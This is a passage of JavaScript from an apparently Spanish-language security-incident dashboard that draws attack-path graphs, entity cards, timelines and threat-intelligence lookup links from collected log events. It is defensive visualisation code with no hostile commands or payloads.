    const c = graphNodeColor(n);
    const kind = n.type === 'host' ? n.kind : n.type === 'ip' ? (n.ext ? 'globe' : 'building') : 'user';
    const label = shortTxt(n.label, 22);
    const w = Math.min(180, Math.max(92, label.length * 6.4 + 18));
    const isCenter = center && n.key === center.key;
    const centerLabel = isCenter ? (n.type === 'user' ? 'CUENTA CENTRAL' : n.type === 'host' ? 'EQUIPO CENTRAL' : 'IP CENTRAL') : '';
    const order = firstByNode.get(n.key);
    return `<g ${isCenter ? '' : `data-gnode="${esc(n.key)}"`} data-x="${n.x}" data-y="${n.y}" data-ent-type="${n.type === 'user' ? 'Usuario' : n.type === 'ip' ? 'IP' : 'Equipo'}" data-ent-val="${esc(n.label)}" data-style="cursor:${isCenter ? 'pointer' : 'grab'}" tabindex="0" role="button" aria-label="${esc(n.label)}">
      ${isCenter ? `<circle cx="${n.x}" cy="${n.y}" r="47" fill="none" stroke="${c}" stroke-width="2" stroke-opacity=".45" filter="url(#starGlow)"/><text x="${n.x}" y="${n.y - 38}" text-anchor="middle" font-size="8.5" font-weight="900" fill="${c}" letter-spacing="1">${centerLabel}</text>` : ''}
      <rect x="${n.x - (isCenter ? 32 : 26)}" y="${n.y - (isCenter ? 32 : 26)}" width="${isCenter ? 64 : 52}" height="${isCenter ? 64 : 52}" rx="15" fill="#0b1222" stroke="${c}" stroke-width="${isCenter ? 3 : 2.4}"/>
      ${iconMarkup(kind, c, n.x, n.y)}
      ${!gAttackMode && order ? `<g pointer-events="none"><circle cx="${n.x + 25}" cy="${n.y - 25}" r="9" fill="#22d3ee" stroke="#060b15" stroke-width="1.5"/><text x="${n.x + 25}" y="${n.y - 21.5}" text-anchor="middle" font-size="8.5" font-weight="900" fill="#0b1020">${order}</text></g>` : ''}
      <rect x="${n.x - w / 2}" y="${n.y + (isCenter ? 36 : 29)}" width="${w}" height="30" rx="6" fill="#060b15" fill-opacity=".9" pointer-events="none"/>
      <text x="${n.x}" y="${n.y + (isCenter ? 48 : 41)}" text-anchor="middle" font-size="10" font-weight="700" fill="#e2e8f0" pointer-events="none">${esc(label)}</text>
      <text x="${n.x}" y="${n.y + (isCenter ? 61 : 54)}" text-anchor="middle" font-size="8" fill="#94a3b8" pointer-events="none">${n.type === 'ip' ? (n.ext ? 'IP externa' : 'IP interna') : n.type === 'user' ? 'cuenta' : (n.kind === 'server' ? 'servidor' : n.kind === 'globe' ? 'servicio' : 'estación')} · ${n.n} ev.</text>
    </g>`;
  };
  nodes.forEach((n) => { s += drawNode(n); });
  if (gAttackMode) {
    const pairs = new Map();
    const badges = [];
    ATTACK_STEPS.forEach((st) => {
      let badge = false;
      (st.travel && st.travel.segments ? st.travel.segments : []).forEach((seg) => {
        const A = nodeMap[seg.a], B = nodeMap[seg.b];
        if (!A || !B) return;
        const p = sbPath(A, B, 'edge');
        const pk = seg.a + '>' + seg.b;
        if (!pairs.has(pk)) pairs.set(pk, { d: p.d, n: st.n, sev: st.sev });
        if (!badge && (st.lateral || st.change || st.tactic === 'Impact' || st.tactic === 'Privilege Escalation' || st.n === 1)) {
          badges.push({ n: st.n, x: p.mx, y: p.my, sev: st.sev });
          badge = true;
        }
      });
    });
    pairs.forEach((p) => {
      const col = COL[p.sev] || '#f97316';
      s += `<path d="${p.d}" fill="none" stroke="${col}" stroke-width="2.4" stroke-opacity=".88" stroke-dasharray="7 4" marker-end="url(#starArrow)" pointer-events="none"/>`;
    });
    badges.forEach((b) => {
      const col = COL[b.sev] || '#f97316';
      s += `<g data-attack-step="${b.n}" data-style="cursor:pointer" tabindex="0" role="button" aria-label="Paso ${b.n}">
        <circle cx="${b.x}" cy="${b.y}" r="11" fill="#0b1222" stroke="${col}" stroke-width="2"/>
        <text x="${b.x}" y="${b.y + 4}" text-anchor="middle" font-size="9" font-weight="900" fill="#fff">${b.n}</text>
      </g>`;
    });
  }
  s += `</svg>`;
  const cards = gAttackMode ? `<div class="attack-strip">${ATTACK_STEPS.length ? ATTACK_STEPS.map((st) => `<button class="attack-step" type="button" data-attack-step="${st.n}">
      <span class="n">${st.n}</span><small>${st.t0 ? fmt(st.t0).slice(5, 16) : 's/f'} · ${esc(st.plain)}</small>
      <b>${esc(shortTxt(st.short || st.title, 52))}</b>
      <em>${esc(shortTxt(st.process || '—', 64))}</em>
    </button>`).join('') : '<span class="muted">Sin pasos para este incidente.</span>'}</div>` : '';
  $('graph').innerHTML = `<div data-style="position:relative">${s}</div>${cards}`;
  const gl = $('graphLegend');
  if (gl) {
    const listRow = (n, color) => `<div class="gl-row"><span class="gl-sw" data-style="background:${color}"></span><span>${esc(n.label)}</span></div>`;
    const extIps = [...(center && center.type === 'ip' && center.ext ? [center] : []), ...others.ips.filter((n) => n.ext)];
    const intIps = [...(center && center.type === 'ip' && !center.ext ? [center] : []), ...others.ips.filter((n) => !n.ext)];
    const userList = [...(center && center.type === 'user' ? [center] : []), ...others.users];
    const hostList = [...(center && center.type === 'host' ? [center] : []), ...others.hosts];
    const centerColor = center ? graphNodeColor(center) : '#22d3ee';
    gl.innerHTML = `
      <div class="gl-block"><h4>Centro de la estrella</h4><div class="gl-row"><span class="gl-sw" data-style="background:${centerColor}"></span><span><b>${esc(center ? center.label : '—')}</b></span></div><p>${center ? (center.type === 'user' ? 'Cuenta central' : center.type === 'host' ? 'Equipo central' : 'IP central') + ' · ' + center.n + ' evento(s)' : ''}</p></div>
      <div class="gl-block"><h4>Identidades visibles</h4>
        ${extIps.length ? `<div class="gl-row"><span class="gl-sw" data-style="background:#f43f5e"></span><span><b>IP externa</b></span></div>${extIps.slice(0, 3).map((n) => listRow(n, '#f43f5e')).join('')}` : ''}
        ${intIps.length ? `<div class="gl-row"><span class="gl-sw" data-style="background:#f97316"></span><span><b>IP interna</b></span></div>${intIps.slice(0, 3).map((n) => listRow(n, '#f97316')).join('')}` : ''}
        ${userList.length ? `<div class="gl-row"><span class="gl-sw" data-style="background:#8b5cf6"></span><span><b>Cuentas</b></span></div>${userList.slice(0, 3).map((n) => listRow(n, '#8b5cf6')).join('')}` : ''}
        ${hostList.length ? `<div class="gl-row"><span class="gl-sw" data-style="background:#22d3ee"></span><span><b>Destinos</b></span></div>${hostList.slice(0, 4).map((n) => listRow(n, graphNodeColor(n))).join('')}` : ''}
      </div>
      <div class="gl-block"><h4>Color de cada línea</h4>
        <div class="gl-row"><span class="gl-line" data-style="background:#f43f5e"></span><span>Crítico</span></div>
        <div class="gl-row"><span class="gl-line" data-style="background:#f97316"></span><span>Alto</span></div>
        <div class="gl-row"><span class="gl-line" data-style="background:#eab308"></span><span>Medio</span></div>
        <div class="gl-row"><span class="gl-line" data-style="background:#64748b"></span><span>Sin hallazgo</span></div>
        ${gAttackMode ? '<div class="gl-row"><span class="gl-line dash"></span><span>Ruta del atacante</span></div>' : ''}
        <p>Cada línea une exactamente los dos nodos que toca. El color indica la <b>severidad máxima</b> de esa relación, no el tipo de activo.</p>
      </div>
      <div class="gl-block"><h4>Orden de procesos</h4>
        <div class="gl-seq">${ATTACK_STEPS.slice(0, 12).map((st) => `<button type="button" class="gl-seq-btn" data-attack-step="${st.n}"><span class="n">${st.n}</span><span><b>${st.t0 ? fmt(st.t0).slice(5, 16) : 's/f'}</b> · ${esc(shortTxt(st.short || st.title, 36))}</span></button>`).join('')}</div>
        <p>El número junto a cada nodo indica el primer paso en que apareció. Clic en un paso para ver su proceso.</p>
      </div>
      <div class="gl-block"><h4>Cómo interactuar</h4><p>Arrastra un nodo para reubicarlo y pulsa <b>Ajustar</b> para volver a la estrella. Clic en un nodo abre su ficha; en modo ataque, clic en un número o tarjeta abre el proceso del paso.</p></div>`;
  }
}
function openStepsFor(kind, value) {
  const all = attackStepsFor(null);
  ATTACK_STEPS = all;
  const steps = all.filter((s) => kind === 'cat' ? s.cat === value : s.tactic === value);
  openModal(`Pasos · ${value}`, `
    <p class="muted">${steps.length} paso(s) de todos los incidentes recolectados. Cada tarjeta abre el proceso y la evidencia del salto.</p>
    ${steps.length ? `<div class="attack-mini">${steps.map((s) => `<button class="attack-step" type="button" data-attack-step="${s.n}">
      <span class="n">${s.n}</span><small>${s.t0 ? fmt(s.t0) : 's/f'} · ${esc(s.plain)}</small>
      <b>${esc(shortTxt(s.short || s.title, 54))}</b>
      <em>${esc(shortTxt(s.process || '—', 68))}</em>
    </button>`).join('')}</div>` : '<p class="muted">No hay pasos de este tipo.</p>'}`);
}
function openAttackStep(st) {
  if (!st) return;
  const evs = (st.evidence && st.evidence.length) ? st.evidence : [];
  openModal(`Paso ${st.n} · ${st.plain}`, `
    <div class="row" data-style="justify-content:flex-start"><span class="badge ${st.sev}">${st.sev}</span><span class="pill">${st.t0 ? fmt(st.t0) : 'sin fecha'}</span><span class="pill">${esc(st.mitre.join(', ') || 'sin técnica')}</span></div>
    <h3>Acción observada</h3>
    <p>${esc(st.title)}</p>
    <p class="muted">${esc(st.desc || '')}</p>
    <h3>Proceso / acción ejecutada</h3>
    <div class="sb-proc"><span>Comando o evento</span><code>${esc(st.process || '—')}</code></div>
    <h3>Ruta e impacto</h3>
    <div class="table-wrap"><table><tbody>
      <tr><th scope="row">Ruta</th><td>${esc((st.travel && st.travel.route) || '—')}</td></tr>
      <tr><th scope="row">Cuenta</th><td>${esc(st.account || '—')}</td></tr>
      <tr><th scope="row">Qué cambió</th><td>${esc(st.change || '—')}</td></tr>
      <tr><th scope="row">Cuentas comprometidas</th><td>${esc(st.compromised ? (st.users.join(', ') || '—') : 'sin evidencia de compromiso en este paso')}</td></tr>
    </tbody></table></div>
    <h3>Evidencia</h3>
    ${evs.length ? evTable(evs, 6) : '<p class="muted">Sin muestra de evidencia.</p>'}`);
}

/* ---------- ficha de activo / cuenta ---------- */
/* Pivotes: chips clicables que abren la ficha de otra cuenta, IP o equipo. */
function pivotChips(list, type) {
  return list.length ? list.map((x) => `<button class="chip link" type="button" data-open-entity="${esc(type)}" data-entity-val="${esc(x)}">${esc(x)}</button>`).join('') : '<span class="muted">—</span>';
}
/* Línea de tiempo de la entidad: eventos con fecha y hallazgos (en la fecha de su primer evento). */
function timelineEntity(evs, fs) {
  const items = [];
  evs.forEach((e) => { if (!e.aprox && e.ts) items.push({ ts: e.ts, kind: 'Evento', text: [e.detail, e.user, e.ip, hostOf(e)].filter(Boolean).join(' · ') }); });
  fs.forEach((f) => { if (f.t0) items.push({ ts: f.t0, kind: 'Hallazgo', text: f.id + ' · ' + f.title + ' (' + f.sev + ')', key: f.key }); });
  if (!items.length) return '<p class="muted">Sin eventos con fecha para construir la línea de tiempo.</p>';
  items.sort((a, b) => a.ts - b.ts);
  const sinFecha = evs.filter((e) => e.aprox).length;
  const shown = items.slice(0, 200);
  const rows = shown.map((it) => `<tr${it.key ? ` data-fkey="${esc(it.key)}" class="tl-link"` : ''}><td>${fmt(it.ts)}</td><td>${esc(it.kind)}</td><td>${esc(it.text)}</td></tr>`).join('');
  const nota = (items.length > shown.length ? `Mostrando ${fmtN(shown.length)} de ${fmtN(items.length)} elementos. ` : '') + (sinFecha ? `${fmtN(sinFecha)} evento(s) sin fecha no aparecen en la línea de tiempo.` : '');
  return `<div class="table-wrap"><table><caption class="sr-only">Línea de tiempo de la entidad</caption><thead><tr><th scope="col">Fecha/hora</th><th scope="col">Tipo</th><th scope="col">Detalle</th></tr></thead><tbody>${rows}</tbody></table></div><p class="muted small">${nota}</p>`;
}
function openEntity(type, value) {
  if (!value) { toast('La entidad no tiene valor.', 'warn'); return; }
  const key = type + ':' + value;
  const r = RISK[key] || { score: 0, n: 0, events: 0 };
  const fs = FINDINGS.filter((f) => (type === 'Usuario' ? f.users : type === 'IP' ? f.ips : f.hosts).includes(value));
  const evs = EVT.filter((e) => !e.ignored && (type === 'Usuario' ? e.user === value : type === 'IP' ? e.ip === value : hostOf(e) === value));
  const first = evs.length ? evs.reduce((a, b) => a.ts < b.ts ? a : b) : null;
  const last = evs.length ? evs.reduce((a, b) => a.ts > b.ts ? a : b) : null;
  const relUsers = uniq(evs.map((e) => e.user).filter(Boolean)).slice(0, 12);
  const relIps = uniq(evs.map((e) => e.ip).filter(Boolean)).slice(0, 12);
  const relHosts = uniq(evs.map(hostOf).filter(Boolean)).slice(0, 12);
  const kind = type === 'Equipo' ? hostKind(value) : '';
  const typeText = type === 'Usuario' ? 'Cuenta de usuario' : type === 'IP' ? (isPrivate(value) ? 'Dirección IP interna' : 'Dirección IP externa') : (kind === 'server' ? 'Servidor (destino)' : kind === 'globe' ? 'Servicio de red (destino)' : 'Estación de trabajo (destino)');
  const curInc = $('gInc').value ? INCIDENTS.find((i) => i.id === $('gInc').value) : null;
  ATTACK_STEPS = attackStepsFor(curInc);
  const mine = ATTACK_STEPS.filter((s) => s.users.includes(value) || s.hosts.includes(value) || s.origins.includes(value)).slice(0, 10);
  const fk = (v) => esc(v);
  openModal(`${type}: ${value}`, `
    <div class="row" data-style="justify-content:flex-start"><span class="pill">Riesgo ${r.score}</span><span class="pill">${fs.length} hallazgo(s)</span><span class="pill">${fmtN(r.events)} evento(s) con señal</span><span class="pill">${fmtN(evs.length)} evento(s) totales</span></div>
    <p class="muted" data-style="margin:8px 0 0">${esc(typeText)}${first ? ` · actividad entre ${fmt(first.ts)} y ${fmt(last.ts)}` : ' · sin eventos'}</p>
    <h3>Ficha del activo</h3>
    <div class="table-wrap"><table><tbody>
      <tr><th scope="row" data-style="width:210px">Tipo</th><td>${esc(typeText)}</td></tr>
      <tr><th scope="row">Valor</th><td><b>${esc(value)}</b></td></tr>
      <tr><th scope="row">Riesgo acumulado</th><td>${r.score} / 100 · ${fs.length} hallazgo(s)</td></tr>
      <tr><th scope="row">Primera actividad</th><td>${first ? fmt(first.ts) : '—'}</td></tr>
      <tr><th scope="row">Última actividad</th><td>${last ? fmt(last.ts) : '—'}</td></tr>
      <tr><th scope="row">Departamento</th><td>${esc((evs.find((e) => e.dept) || {}).dept || '—')}</td></tr>
    </tbody></table></div>
    <h3>Relaciones observadas</h3>
    <div class="g3">
      <div><b class="muted small">Cuentas</b><br>${pivotChips(relUsers.filter((u) => u !== (type === 'Usuario' ? value : null)), 'Usuario')}</div>
      <div><b class="muted small">IP de origen</b><br>${pivotChips(relIps.filter((ip) => ip !== (type === 'IP' ? value : null)), 'IP')}</div>
      <div><b class="muted small">Destinos</b><br>${pivotChips(relHosts.filter((h) => h !== (type === 'Equipo' ? value : null)), 'Equipo')}</div>
    </div>
    <h3>Pasos del atacante</h3>
    ${mine.length ? `<div class="attack-mini">${mine.map((s) => `<button class="attack-step" type="button" data-attack-step="${s.n}"><span class="n">${s.n}</span><small>${s.t0 ? fmt(s.t0).slice(5, 16) : 's/f'} · ${esc(s.plain)}</small><b>${esc(shortTxt(s.short || s.title, 48))}</b><em>${esc(shortTxt(s.process || '—', 56))}</em></button>`).join('')}</div>` : '<p class="muted">No hay pasos del atacante asociados a esta entidad.</p>'}
    <div class="row noprint" data-style="justify-content:flex-start;margin-top:8px"><button class="ghost sm" type="button" data-g-attack="1">🕵️ Ver ruta en el mapa</button></div>
    <h3>Hallazgos asociados</h3>
    ${fs.length ? `<div class="table-wrap"><table><thead><tr><th>ID</th><th>Criticidad</th><th>Hallazgo</th><th>MITRE</th></tr></thead><tbody>${fs.map((f) => `<tr data-fkey="${esc(f.key)}"><td>${f.id}</td><td><span class="badge ${f.sev}">${f.sev}</span></td><td>${esc(f.title)}</td><td>${esc(f.mitre.join(', ') || '—')}</td></tr>`).join('')}</tbody></table></div>` : '<p class="muted">Sin hallazgos asociados.</p>'}
    <h3>Línea de tiempo</h3>
    ${timelineEntity(evs, fs)}
    <h3>Eventos (muestra)</h3>
    ${evs.length ? evTable(evs, 12) : '<p class="muted">Sin eventos.</p>'}
    <div class="row" data-style="margin-top:10px;justify-content:flex-start">
      <button class="ghost sm" type="button" data-explo-field="${type === 'Usuario' ? 'user' : type === 'IP' ? 'ip' : 'dest'}" data-explo-value="${esc(value)}">Ver todos sus eventos</button>
      <button class="ghost sm" type="button" data-copy="${esc(value)}">⧉ Copiar valor</button>
    </div>`);
}


/* =========================================================
   Sandbox: mapa de ataque, iconos y reproducción MITRE
   ========================================================= */
const VIZ = { bg: '#060b15', panel: '#0b1222', line: '#1c2942', grid: '#16233a', txt: '#e2e8f0', mut: '#94a3b8', purple: '#a78bfa', cyan: '#22d3ee' };
const SB_W = 1320, SB_H = 1100;
const SB_LIMIT = { origins: 10, users: 10, hosts: 10 };

function enlaces(tipo, v) {
  if (!v) return '';
  if (tipo === 'IP' && isPrivate(v)) return '<span class="muted small">IP privada · sin consulta externa</span>';
  const q = encodeURIComponent(v);
  let out = [];
  if (tipo === 'IP') out = [['VirusTotal', `https://www.virustotal.com/gui/ip-address/${q}`], ['AbuseIPDB', `https://www.abuseipdb.com/check/${q}`], ['Shodan', `https://www.shodan.io/host/${q}`]];
  else if (tipo === 'Dominio' || tipo === 'URL') out = [['VirusTotal', `https://www.virustotal.com/gui/search/${q}`]];
  else if (tipo === 'Hash') out = [['VirusTotal', `https://www.virustotal.com/gui/file/${q}`]];
  return out.map(([n, u]) => `<a class="chip" data-style="text-decoration:none" href="${esc(u)}" target="_blank" rel="noopener noreferrer" referrerpolicy="no-referrer">${esc(n)} ↗</a>`).join('');
}

const LOGON_TXT = { '2': 'interactivo', '3': 'red', '4': 'batch', '5': 'servicio', '7': 'desbloqueo', '10': 'RDP' };
const tipoCorto = (e) => [e.eid ? ('ID ' + e.eid) : null, e.logon ? ('logon ' + e.logon + (LOGON_TXT[e.logon] ? ' ' + LOGON_TXT[e.logon] : '')) : null, e.isFail ? 'fallido' : (e.isOk ? 'exitoso' : null)].filter(Boolean).join(' · ') || (e.proc ? 'proceso' : 'evento');
const shortTxt = (s, n = 18) => { s = String(s || ''); return s.length > n ? s.slice(0, n - 1) + '…' : s; };
const nr = () => 24;

function hostKind(label) {
  const s = String(label || '').toUpperCase();
  if (/^\d{1,3}(\.\d{1,3}){3}(:\d+)?$/.test(s)) return 'globe';
  if (/^(DC|SRV|FS|DB|WEB|APP|SQL|EXCH|MAIL|VPN|FW|PROXY|AD|CA)([-_]?\d|\b)/.test(s) || /(^|[-_\\/])(SRV|DC|DB|WEB|APP|SQL)([-_\\/]|\d|$)/.test(s)) return 'server';
  return 'desktop';
}
function nodeKind(n) {
  if (n.type === 'user') return 'user';
  if (n.type === 'ip') return n.ext ? 'globe' : 'building';
  return n.kind || hostKind(n.label);
}
const ICONS = {
  user: '<circle cx="12" cy="8" r="4"/><path d="M4 21c0-4.4 3.6-8 8-8s8 3.6 8 8"/>',
  globe: '<circle cx="12" cy="12" r="9"/><path d="M3 12h18M12 3c3 3 3 15 0 18M12 3c-3 3-3 15 0 18"/>',
  building: '<path d="M4 21V5a1 1 0 0 1 1-1h9a1 1 0 0 1 1 1v16M15 21V9h4a1 1 0 0 1 1 1v11M2 21h20"/><path d="M7 8h2M11 8h2M7 12h2M11 12h2M7 16h2M11 16h2"/>',
  desktop: '<rect x="3" y="4" width="18" height="12" rx="2"/><path d="M8 20h8M12 16v4"/>',
  server: '<rect x="4" y="3" width="16" height="18" rx="2"/><path d="M8 8h8M8 12h8M8 16h8"/><circle cx="7.5" cy="8" r=".7"/><circle cx="7.5" cy="12" r=".7"/><circle cx="7.5" cy="16" r=".7"/>'
};
function iconMarkup(kind, color, x, y) {
  return `<g transform="translate(${x - 12},${y - 12})" fill="none" stroke="${color}" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" pointer-events="none">${ICONS[kind] || ICONS.desktop}</g>`;
}
function nodeColor(n) {
  if (n.type === 'ip') return n.ext ? '#f43f5e' : '#f97316';
  if (n.type === 'user') return '#8b5cf6';
  return n.kind === 'server' ? '#22d3ee' : '#38bdf8';
}
function nodeSub(n) {
  if (n.type === 'ip') return n.ext ? 'origen externo' : 'origen interno';
  if (n.type === 'user') return 'cuenta';
  return n.kind === 'server' ? 'servidor' : n.kind === 'globe' ? 'servicio' : 'estación';
}

/* ---------- modelo del grafo ---------- */
function sbBuild(inc) {
  const ev = (inc.events || []).filter((e) => !e.aprox).slice().sort((a, b) => a.ts - b.ts);
  const nodes = {}, edges = {}, tac = {};
  const node = (key, label, type) => {
    if (!nodes[key]) nodes[key] = { key, label, type, ext: type === 'ip' && !isPrivate(label), kind: type === 'host' ? hostKind(label) : null, evs: [] };
    return nodes[key];
  };
  inc.findings.forEach((f) => f.ids.forEach((id) => { (tac[id] = tac[id] || new Set()).add(f.tactic); }));
  ev.forEach((e) => {
    if (e.ip) node('I' + e.ip, e.ip, 'ip').evs.push(e.id);
    if (e.user) node('U' + e.user, e.user, 'user').evs.push(e.id);
    const h = hostOf(e);
    if (h) node('H' + h, h, 'host').evs.push(e.id);
  });
  const link = (a, b, kind, e) => {
    if (!nodes[a] || !nodes[b]) return;
    const k = kind + '|' + a + '>' + b;
    const x = edges[k] = edges[k] || { k, a, b, kind, ids: [], types: {}, fail: false, sev: null };
    if (!x.ids.includes(e.id)) x.ids.push(e.id);
    const t = tipoCorto(e); x.types[t] = (x.types[t] || 0) + 1;
    if (e.isFail) x.fail = true;
    const fs = FLAG[e.id] && FLAG[e.id].sev;
    if (fs && (!x.sev || SEV[fs] > SEV[x.sev])) x.sev = fs;
  };
  ev.forEach((e) => {
    const h = hostOf(e);
    if (e.ip && e.user) link('I' + e.ip, 'U' + e.user, 'ext', e);
    else if (e.ip && h) link('I' + e.ip, 'H' + h, 'ext', e);
    if (e.user && h) link('U' + e.user, 'H' + h, 'int', e);
  });
  const byU = {};
  ev.forEach((e) => { const h = hostOf(e); if (e.user && h) (byU[e.user] = byU[e.user] || []).push(e); });
  Object.values(byU).forEach((list) => {
    for (let i = 1; i < list.length; i++) {
      const a = hostOf(list[i - 1]), b = hostOf(list[i]);
      if (a !== b) link('H' + a, 'H' + b, 'lat', list[i]);
    }
  });
  const shared = {};
  Object.values(edges).filter((x) => x.kind === 'ext').forEach((x) => { (shared[x.b] = shared[x.b] || new Set()).add(x.a); });
  const rel = {};
  Object.entries(shared).forEach(([t, set]) => {
    const ips = [...set].filter((k) => nodes[k] && nodes[k].ext);
    for (let i = 0; i < ips.length; i++) for (let j = i + 1; j < ips.length; j++) {
      const [a, b] = [ips[i], ips[j]].sort();
      const pk = a + '>' + b;
      rel[pk] = rel[pk] || { k: pk, a, b, comp: [] };
      rel[pk].comp.push(nodes[t].label);
    }
  });
  return { nodes, edges, rel, tac, events: ev, omitted: { origins: 0, users: 0, hosts: 0 } };
}
function sbLayout(g) {
  const all = Object.values(g.nodes);
  const originsAll = all.filter((n) => n.type === 'ip').sort((x, y) => (y.ext - x.ext) || (y.evs.length - x.evs.length));
  const usersAll = all.filter((n) => n.type === 'user').sort((x, y) => y.evs.length - x.evs.length);
  const hostsAll = all.filter((n) => n.type === 'host').sort((x, y) => y.evs.length - x.evs.length);
  const firstTs = (n) => arrMin(n.evs.map((id) => (EVT[id] ? EVT[id].ts : Infinity)));
  const centerNode = originsAll.find((n) => n.ext) || originsAll.slice().sort((a, b) => (firstTs(a) - firstTs(b)) || (b.evs.length - a.evs.length))[0] || usersAll[0] || hostsAll[0];
  const origins = originsAll.filter((n) => n !== centerNode).slice(0, SB_LIMIT.origins);
  const users = usersAll.slice(0, SB_LIMIT.users);
  const hosts = hostsAll.slice(0, SB_LIMIT.hosts);
  g.omitted = { origins: Math.max(0, originsAll.length - origins.length - (centerNode ? 1 : 0)), users: Math.max(0, usersAll.length - users.length), hosts: Math.max(0, hostsAll.length - hosts.length) };
  const cx = SB_W / 2, cy = 550;
  const ring = (list, radius, offset) => list.forEach((n, i) => {
    const a = -Math.PI / 2 + offset + (i * Math.PI * 2) / Math.max(1, list.length);
    n.x = cx + Math.cos(a) * radius;
    n.y = cy + Math.sin(a) * radius;
    const o = SB.pos[n.key];
    if (o) { n.x = o.x; n.y = o.y; }
  });
  if (centerNode) {
    centerNode.x = cx; centerNode.y = cy;
    const o = SB.pos[centerNode.key];
    if (o) { centerNode.x = o.x; centerNode.y = o.y; }
  }
  ring(origins, 220, 0.16);
  ring(users, 360, -0.08);
  ring(hosts, 480, 0.22);
  g.center = centerNode;
  g.vis = new Set([centerNode, ...origins, ...users, ...hosts].filter(Boolean).map((n) => n.key));
}
function sbPath(A, B, kind) {
  const rA = nr(A), rB = nr(B);
  if (kind === 'lat') {
    const down = B.y > A.y;
    const x1 = A.x + rA * 0.55, y1 = A.y + (down ? rA : -rA), x2 = B.x + rB * 0.55, y2 = B.y + (down ? -rB : rB);
    return { d: `M${x1},${y1} C${x1 + 120},${y1} ${x2 + 120},${y2} ${x2},${y2}`, mx: (x1 + x2) / 2 + 70, my: (y1 + y2) / 2 };
  }
  const sx = A.x + rA, ex = B.x - rB, mx = (sx + ex) / 2;
  return { d: `M${sx},${A.y} C${mx},${A.y} ${mx},${B.y} ${ex},${B.y}`, mx, my: (A.y + B.y) / 2 };
}
function sbHi(x) {
  if (SB.edge) return x.k === SB.edge;
  if (SB.sel) return x.a === SB.sel || x.b === SB.sel;
  if (SB.playRoute && SB.playRoute.size) return SB.playRoute.has(x.k);
  if (SB.playIds && SB.playIds.size) return x.ids.some((id) => SB.playIds.has(id));
  if (SB.evt !== null) return x.ids.includes(SB.evt);
  if (SB.filt === 'fallidos') return x.fail;
  if (SB.filt === 'exitosos') return !x.fail && x.kind !== 'lat';
  if (SB.filt === 'laterales') return x.kind === 'lat';
  if (mTac) return x.ids.some((id) => SB.g.tac[id] && SB.g.tac[id].has(mTac));
  return true;
}
function sbMarks() { return Array.isArray(MARKS[SB.incKey]) ? MARKS[SB.incKey] : []; }
function sbTogglePendiente(key) {
  const m = sbMarks().slice();
  const i = m.indexOf(key);
  if (i >= 0) m.splice(i, 1); else m.push(key);
  MARKS[SB.incKey] = m;
  lsSet('marks:' + DS_KEY, MARKS); auditLog('Marca para investigar', key);
}

/* ---------- mapa ---------- */
function renderSbMap() {
  const g = SB.g, box = $('sbMap'); if (!g || !box) return;
  sbLayout(g);
  const vis = g.vis, marks = sbMarks();
  const play = !!((SB.playIds && SB.playIds.size) || (SB.playRoute && SB.playRoute.size));
  const seen = play && SB.playSeen ? SB.playSeen : null;
  if (seen && g.center) seen.add(g.center.key);
  const edges = Object.values(g.edges).filter((x) => vis.has(x.a) && vis.has(x.b) && (!seen || (seen.has(x.a) && seen.has(x.b))));
  const rels = Object.values(g.rel).filter((r) => vis.has(r.a) && vis.has(r.b) && (!seen || (seen.has(r.a) && seen.has(r.b))));
  const nodes = [...vis].map((k) => g.nodes[k]).filter((n) => n && (!seen || seen.has(n.key)));
  const focus = play || !!SB.sel || !!SB.edge || SB.evt !== null || SB.filt !== 'todos' || !!mTac;
  const hi = edges.filter(sbHi).map((x) => ({ x, t: arrMin(x.ids.map((id) => +EVT[id].ts)) })).sort((a, b) => a.t - b.t);
  const orden = {}; hi.forEach((h, i) => { orden[h.x.k] = i + 1; });
  const showLbl = (SB.zoom >= 1.2 || SB.evt !== null || SB.sel || SB.edge) && !play;
  const showOrder = !play && (SB.filt !== 'todos' || mTac || SB.evt !== null || SB.sel || SB.edge);
  let s = `<svg id="sbSvg" viewBox="0 0 ${SB_W} ${SB_H}" width="100%" role="img" aria-label="Mapa de ataque del incidente" data-style="display:block;border-radius:12px;cursor:${SB.pan ? 'grabbing' : 'grab'};user-select:none;touch-action:none" font-family="system-ui,Segoe UI,sans-serif">
  <defs>
    <pattern id="gridS" width="32" height="32" patternUnits="userSpaceOnUse"><path d="M32 0H0V32" fill="none" stroke="${VIZ.grid}" stroke-width="1"/></pattern>
    <marker id="arrS" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="5" markerHeight="5" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#94a3b8"/></marker>
    <filter id="sbFxGlow" x="-60%" y="-60%" width="220%" height="220%"><feGaussianBlur stdDeviation="4" result="b"/><feMerge><feMergeNode in="b"/><feMergeNode in="SourceGraphic"/></feMerge></filter>
  </defs>
  <rect class="bg" x="-3000" y="-3000" width="7000" height="7000" fill="${VIZ.bg}"/>
  <rect x="-3000" y="-3000" width="7000" height="7000" fill="url(#gridS)" pointer-events="none"/>
  <g transform="translate(${SB.px},${SB.py}) scale(${SB.zoom})">`;
  s += `<text x="20" y="26" fill="#94a3b8" font-size="10" font-weight="700" pointer-events="none">SANDBOX · ${esc(SB.inc || '')} · MAPA ESTRELLA</text>`;
  s += `<text x="${SB_W / 2}" y="48" text-anchor="middle" fill="#8b9ab8" font-size="10" font-weight="700" pointer-events="none">CENTRO: ${esc(g.center ? g.center.label : '—')} · ANILLOS: ORÍGENES → CUENTAS → DESTINOS</text>`;
  s += `<circle cx="${SB_W / 2}" cy="550" r="220" fill="none" stroke="#22304d" stroke-dasharray="3 7" pointer-events="none"/>
        <circle cx="${SB_W / 2}" cy="550" r="360" fill="none" stroke="#22304d" stroke-dasharray="3 7" pointer-events="none"/>
        <circle cx="${SB_W / 2}" cy="550" r="480" fill="none" stroke="#22304d" stroke-dasharray="3 7" pointer-events="none"/>`;
  rels.forEach((r) => {
    const A = g.nodes[r.a], B = g.nodes[r.b]; if (!A || !B) return;
    const d = `M${A.x - nr(A)},${A.y} C${A.x - 90},${A.y} ${B.x - 90},${B.y} ${B.x - nr(B)},${B.y}`;
    s += `<path d="${d}" fill="none" stroke="#a78bfa" stroke-width="1.5" stroke-dasharray="3 4" stroke-opacity="0.7"><title>Atacantes relacionados: ${esc(A.label)} y ${esc(B.label)} · comparten ${esc(r.comp.join(', '))}</title></path>`;
    s += `<text x="${A.x - 105}" y="${(A.y + B.y) / 2}" text-anchor="end" font-size="8" fill="#c4b5fd" pointer-events="none">comparten ${esc(shortTxt(r.comp[0], 14))}</text>`;
  });
  edges.forEach((x) => {
